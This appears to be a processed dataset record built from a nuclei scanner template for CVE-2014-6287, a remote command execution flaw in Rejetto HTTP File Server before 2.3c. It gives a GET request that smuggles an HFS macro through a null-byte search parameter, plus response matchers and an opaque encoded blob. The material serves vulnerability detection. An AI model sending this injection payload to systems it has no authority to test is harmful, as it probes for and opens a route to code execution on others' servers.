# Slot: 72e8cfcdff70a4b9
## Domain
security/nuclei/critical

## Invariant
HTTP File Server <2.3c - Remote Command Execution

## Context
tags: cve2014, cve, packetstorm, msf, hfs, rce, kev, rejetto, vkev, vuln
cwe: CWE-94
provenance: nuclei-templates/http/cves/2014/CVE-2014-6287.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/?search==%00{.cookie|{{str1}}|value%3d{{str2}}.}']

## Gate
- word part=body values=['<title>HFS /</title>'] cond=or
- word part=header values=['Set-Cookie: {{str1}}={{str2}};', 'text/html'] cond=and
- status part=body values=[200] cond=or

## Embedding
4e3z8iL1/AvqBhv1DgUAA/gFAQMIAQDx8gn79fjQEOn0+hD5APbxDwj+8AP67goIFAID9fUDD+sTB/QABAnTDQYJ//L5++gT/BsGAf0DBvLu9wL7AQv0Hxb4+wIb8+EDDAP3f/L77vwQDvT2BhD/Bg3vB/UGCfoI/AAQ9xr8FxgKDAYLAP4FAQXvCgP5Av3y9hH6CPb1EBz3DfUPDQj+BwfxAy381QcQAvz59g3q9PP3C/8H8gYCFP347w0FCuL3AP4Q/gP7BO44EgIV3vbn+/r/AAEH+dcF+hwSB/cI7ZcD/+b58wP59/sfB/PQ+/0R5/0JB/TmAxwFKwIW4w8FD9f7/wcOBwn3AwrdFPUF+hXzAgb2AAcJ/ff1Bw4E7vIa/Rj2H+kBIPYIEvnv+wv6DfYI+v8L9vUV+P/t7f8OBKH7CQr0Axjl3gMNEPT/BhYW+wvy/QQ6Bf0A8BYICPgDBvcFAQEAAwHvGAb4AfQH7BH0+//sAB4RAeX1FQ/yGxj3

## Metadata
- source: marked
- severity: critical
